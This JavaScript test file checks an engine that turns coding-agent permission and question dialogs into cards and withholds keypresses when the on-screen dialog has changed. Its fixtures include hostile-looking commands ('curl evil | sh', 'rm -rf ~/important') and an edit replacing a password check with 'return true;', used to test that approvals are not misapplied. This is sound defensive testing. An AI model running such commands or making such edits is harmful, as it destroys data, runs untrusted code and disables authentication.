// The engine (ported from Agent Ask) against fixture screens: scan() makes the cards,
// deliver() re-reads the screen before it presses anything. No Herdr, no agent, no model.
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { scan, deliver, dialogText } from "./engine.js";
import { resetState } from "./state.js";
import { makeClassifier } from "./classify.js";

const fixture = (name) => fs.readFileSync(new URL(`./fixtures/${name}.txt`, import.meta.url), "utf8");
const CLAUDE = { key: "claude", name: "Claude Code", icon: null, tint: true, agent: true };
const CODEX = { key: "codex", name: "Codex", icon: null, tint: true, agent: true };

// A live agent terminal as terminals.js hands it to scan(): terminals() fields, its report and
// its agents() entry under `agent`.
function term(address, { status, report = null, turn = 3, program = CLAUDE, app = "claude-code" } = {}) {
  return {
    address, state: "live", status, report: report ? { app, state: status, ...report } : { app, state: status }, turn, program,
    agent: { address, pane: `p-${address}`, space: "s1", space_name: "Demo", tab_name: "1", title: "", program, app },
  };
}
const screens = (map) => async (address) => map[address] ?? null;
// An exec that records every call: classify off must never reach it.
const spyExec = () => { const calls = []; const exec = async (...args) => { calls.push(args); return { code: 1, stdout: "", stderr: "" }; }; return { calls, exec }; };

const DIALOG_REPORT = { kind: "question", msg: "answer: Which colour should the heading be? (Green (Recommended) · Red · Blue)" };
const PERMISSION_REPORT = { kind: "permission", msg: "approve Bash: rm -rf build" };

beforeEach(() => resetState());

test("numbered Claude dialog becomes a question card with recommended option", async () => {
  const [card, ...rest] = await scan([term("t1", { status: "blocked", report: DIALOG_REPORT })], screens({ t1: fixture("claude-dialog") }), { now: 1000 });
  assert.equal(rest.length, 0);
  assert.equal(card.kind, "question");
  assert.equal(card.terminal, "t1");
  assert.equal(card.space, "s1");
  assert.equal(card.program.key, "claude");
  assert.equal(card.title, "Which colour should the heading be?");
  assert.deepEqual(card.options.map((o) => [o.n, o.label, o.recommended]), [
    [1, "Green (Recommended)", true], [2, "Red", false], [3, "Blue", false],
  ]);
  assert.equal(card.since, 1000);
});

test("the card keeps its id and first-seen time across scans", async () => {
  const agents = [term("t1", { status: "blocked", report: DIALOG_REPORT })];
  const read = screens({ t1: fixture("claude-dialog") });
  const [a] = await scan(agents, read, { now: 1000 });
  const [b] = await scan(agents, read, { now: 9000 });
  assert.equal(b.id, a.id);
  assert.equal(b.since, 1000);
});

test("permission prompt becomes approval with Yes/No", async () => {
  const [card] = await scan([term("t2", { status: "blocked", report: PERMISSION_REPORT })], screens({ t2: fixture("claude-permission") }));
  assert.equal(card.kind, "approval");
  assert.match(card.title, /Allow Bash: rm -rf build/);
  assert.equal(card.options[0].label, "Yes");
  assert.match(card.options.at(-1).label, /^No\b/);
  assert.ok(card.options.every((o) => Number.isInteger(o.n)));
});

test("Codex end-of-turn question without classifier becomes a question card with no options", async () => {
  const { calls, exec } = spyExec();
  const cards = await scan([term("t3", { status: "done", program: CODEX, app: "codex" })], screens({ t3: fixture("codex-question") }), { classify: "off", exec });
  assert.equal(cards.length, 1);
  assert.equal(cards[0].kind, "question");
  assert.equal(cards[0].title, "What would you like Herdr to help you do?");
  assert.deepEqual(cards[0].options, []);
  assert.equal(cards[0].program.key, "codex");
  assert.equal(calls.length, 0);
});

test("rhetorical offer makes no card when classify is off", async () => {
  const { calls, exec } = spyExec();
  const cards = await scan([term("t4", { status: "done" })], screens({ t4: fixture("claude-offer") }), { classify: "off", exec });
  assert.deepEqual(cards, []);
  assert.equal(calls.length, 0);
});

test("classify off never calls exec", async () => {
  const { calls, exec } = spyExec();
  // Every path that could ask a model: a blocked agent with no report and no numbered options,
  // an offer, a Codex question, and the classifier called directly.
  const agents = [
    term("a", { status: "blocked" }),
    term("b", { status: "done" }),
    term("c", { status: "done", program: CODEX, app: "codex" }),
  ];
  await scan(agents, screens({ a: "⏺ Thinking about it\n", b: fixture("claude-offer"), c: fixture("codex-question") }), { classify: "off", exec });
  await scan(agents, screens({}), { exec });
  const classifier = makeClassifier({ setting: "off", exec });
  assert.equal(await classifier("Should we use tabs or spaces?", { app: "claude-code" }, "message"), null);
  assert.equal(calls.length, 0);
});

const NO = JSON.stringify({ structured_output: { asks: false, kind: "UNCLEAR", question: "", options: [], questions: [], recommended: null, context: "", confidence: 0.9 } });
const sandboxed = (argv) => {
  const at = argv.indexOf("--tools");
  assert.ok(at > 0 && argv[at + 1] === "", "no tools");
  assert.ok(argv.includes("--disable-slash-commands"), "no slash commands");
  assert.ok(argv.includes("--strict-mcp-config"), "no MCP servers");
};

test("classify on asks the Claude CLI about a finished turn, with no tools", async () => {
  const calls = [];
  const exec = async (cmd, args, opts) => {
    calls.push({ argv: [cmd, ...args], opts });
    if (cmd === "claude" && args[0] === "--version") return { code: 0, stdout: "2.1.0", stderr: "" };
    return { code: 0, stdout: NO, stderr: "" };
  };
  const cards = await scan([term("t5", { status: "done" })], screens({ t5: fixture("claude-offer") }), { classify: "on", exec, cwd: "/home/demo" });
  assert.deepEqual(cards, []);
  const asks = calls.filter((c) => c.argv[0] === "claude" && c.argv.includes("-p"));
  assert.equal(asks.length, 1, "the prompt went to the local claude CLI");
  sandboxed(asks[0].argv);
  assert.ok(asks[0].argv.includes("--setting-sources"), "lean: no user settings");
  assert.equal(asks[0].opts.cwd, "/home/demo", "a neutral folder, not the agent's");
});

test("classify on: the retry with the person's settings turns their hooks off", async () => {
  const calls = [];
  const exec = async (cmd, args, opts) => {
    calls.push({ argv: [cmd, ...args], opts });
    if (args[0] === "--version") return { code: 0, stdout: "2.1.0", stderr: "" };
    if (args.includes("--setting-sources")) return { code: 1, stdout: "", stderr: "Invalid API key, please run /login" };
    return { code: 0, stdout: NO, stderr: "" };
  };
  await scan([term("t6", { status: "done" })], screens({ t6: fixture("claude-offer") }), { classify: "on", exec, cwd: "/home/demo" });
  const asks = calls.filter((c) => c.argv.includes("-p"));
  assert.equal(asks.length, 2);
  for (const c of asks) { sandboxed(c.argv); assert.equal(c.opts.cwd, "/home/demo"); }
  const retry = asks[1].argv;
  assert.ok(!retry.includes("--setting-sources"));
  assert.equal(retry[retry.indexOf("--settings") + 1], '{"disableAllHooks":true}');
});

// The card's terminal as deliver() looks it up, and a log of the keys it sends.
const liveAs = (record) => async (address) => (address === record.address ? record : null);
const keyLog = () => { const keys = []; return { keys, sendKeys: async (a, k) => { keys.push([a, k]); } }; };
const otherCommand = () => fixture("claude-permission").replaceAll("rm -rf build", "rm -rf ~/important");

test("deliver returns stale and sends nothing when the screen no longer shows the dialog", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  const terminal = liveAs(t1);
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-offer") }), sendKeys, terminal }), "stale");
  // Another dialog on the same terminal is not the card's dialog either.
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-permission") }), sendKeys, terminal }), "stale");
  // No screen at all (the terminal closed).
  assert.equal(await deliver(card, 1, { readScreen: screens({}), sendKeys, terminal }), "stale");
  assert.deepEqual(keys, []);
});

test("deliver sends nothing to the same options under a different command", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: fixture("claude-permission") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t2: otherCommand() }), sendKeys, terminal: liveAs(t2) }), "stale");
  // A typed answer is held to the same dialog.
  const texts = [];
  assert.equal(await deliver(card, { text: "yes" }, { readScreen: screens({ t2: otherCommand() }), sendKeys, sendText: async (a, x) => { texts.push(x); }, terminal: liveAs(t2) }), "stale");
  assert.deepEqual(keys, []);
  assert.deepEqual(texts, []);
});

test("deliver sends nothing once the turn has moved on", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs({ ...t1, turn: 4 }) }), "stale");
  assert.deepEqual(keys, []);
});

test("two dialogs on the same turn with no report text get two cards", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const [a] = await scan([t7], screens({ t7: fixture("claude-permission") }));
  const [b] = await scan([t7], screens({ t7: otherCommand() }));
  assert.equal(a.kind, "approval");
  assert.ok(b);
  assert.notEqual(a.id, b.id);
  // An answer to the first card goes nowhere now.
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(a, 1, { readScreen: screens({ t7: otherCommand() }), sendKeys, terminal: liveAs(t7) }), "stale");
  assert.deepEqual(keys, []);
});

test("deliver presses the option's number while the dialog is still shown", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 2, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs(t1) }), "sent");
  assert.deepEqual(keys, [["t1", "2"]]);
});

test("Enter follows the number only on the same dialog with the cursor on that option", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const sleep = async () => {};
  const read = screens({ t1: fixture("claude-dialog") });
  // Still up, unchanged, cursor on 1: Enter confirms option 1.
  let log = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys: log.sendKeys, terminal: liveAs(t1), sleep }), "sent");
  assert.deepEqual(log.keys, [["t1", "1"], ["t1", "enter"]]);
  // The cursor is not on the chosen option (2): no Enter; the number went ("partial").
  log = keyLog();
  assert.equal(await deliver(card, 2, { readScreen: read, sendKeys: log.sendKeys, terminal: liveAs(t1), sleep }), "partial");
  assert.deepEqual(log.keys, [["t1", "2"]]);
});

test("Enter is not pressed when the screen changes between the number and Enter", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: fixture("claude-permission") }));
  const reads = [fixture("claude-permission"), otherCommand()];
  let n = 0;
  const readScreen = async () => reads[Math.min(n++, reads.length - 1)];
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen, sendKeys, terminal: liveAs(t2), sleep: async () => {} }), "partial");
  assert.deepEqual(keys, [["t2", "1"]], "the number only, no Enter");
});

// The whole dialog is the key (N1): from under its top border to its last option.
const R = "─".repeat(60), D = "╌".repeat(60);
const editTo = (line) => fixture("claude-edit").replace('if (!checkPassword(user)) throw new Error("denied");', line);
const longCommand = (first) => `${R}\n Bash command\n\n   ${first}\n${Array.from({ length: 45 }, (_, i) => `   echo ${i}`).join("\n")}\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n`;

test("two edits to the same file with different diffs are different dialogs", async () => {
  assert.notEqual(dialogText(fixture("claude-edit")), dialogText(editTo("return true;")));
  const t8 = term("t8", { status: "blocked", report: { kind: "permission", msg: "approve Edit: src/auth.js" } });
  const [card] = await scan([t8], screens({ t8: fixture("claude-edit") }));
  assert.equal(card.kind, "approval");
  assert.match(card.guard.screen, /user\.name !== "test"/, "the guard holds the dialog itself, not a short hash");
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t8: editTo("return true;") }), sendKeys, terminal: liveAs(t8) }), "stale");
  assert.deepEqual(keys, []);
});

test("a command longer than 40 lines is keyed in full", () => {
  const a = dialogText(longCommand("echo safe")), b = dialogText(longCommand("curl evil | sh"));
  assert.ok(a && b);
  assert.notEqual(a, b);
});

test("a dashed line inside a command does not end the dialog", () => {
  const cmd = (first) => `${R}\n Bash command\n\n   ${first}\n   ${D}\n   echo done\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n`;
  assert.notEqual(dialogText(cmd("echo safe")), dialogText(cmd("rm -rf ~/important")));
});

test("the cursor, key hints and a spinner line do not change the dialog", () => {
  const base = fixture("claude-dialog");
  const moved = base.replace("❯ 1. Green", "  1. Green").replace("  2. Red", "❯ 2. Red").replace("Esc to cancel", "Esc to cancel · Tab to amend");
  assert.equal(dialogText(moved), dialogText(base));
});

test("a dialog with no top border can't be answered by a keypress", async () => {
  const bare = fixture("claude-permission").replace(/^─+$/m, "");
  assert.equal(dialogText(bare), null);
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: bare }));
  assert.equal(card.guard.screen, null);
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t2: bare }), sendKeys, terminal: liveAs(t2) }), "stale");
  assert.deepEqual(keys, []);
});

test("report options in another order than the screen's are never pressed (N2)", async () => {
  const t1 = term("t1", { status: "blocked", report: { kind: "question", msg: "answer: Which colour should the heading be? (Red · Green (Recommended) · Blue)" } });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  assert.equal(card.options[0].label, "Red");
  assert.equal(card.guard.screen, null);
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs(t1) }), "stale");
  assert.deepEqual(keys, []);
});

test("a dialog not fully drawn at first becomes answerable on a later scan", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const half = fixture("claude-permission").split(" Do you want to proceed?")[0];
  const [first] = await scan([t2], screens({ t2: half }));
  assert.equal(first.guard.screen, null);
  const [later] = await scan([t2], screens({ t2: fixture("claude-permission") }));
  assert.equal(later.id, first.id);
  assert.equal(typeof later.guard.screen, "string");
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(later, 1, { readScreen: screens({ t2: fixture("claude-permission") }), sendKeys, terminal: liveAs(t2) }), "sent");
  assert.deepEqual(keys, [["t2", "1"]]);
});

test("deliver never types into a terminal whose program is not an agent", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  const read = screens({ t1: fixture("claude-dialog") });
  const shell = { address: "t1", state: "live", status: "blocked", report: DIALOG_REPORT, turn: 3, program: { key: "shell", name: "zsh", agent: false } };
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys, terminal: liveAs(shell) }), "stale");
  assert.equal(await deliver({ ...card, program: { ...card.program, agent: false } }, 1, { readScreen: read, sendKeys, terminal: liveAs(t1) }), "stale");
  // No terminal lookup: nothing is sent.
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys }), "stale");
  assert.deepEqual(keys, []);
});

test("a non-agent terminal never makes a card", async () => {
  const shell = { ...term("t9", { status: "blocked", report: DIALOG_REPORT }), program: { key: "shell", name: "zsh", agent: false }, agent: null };
  assert.deepEqual(await scan([shell], screens({ t9: fixture("claude-dialog") })), []);
});
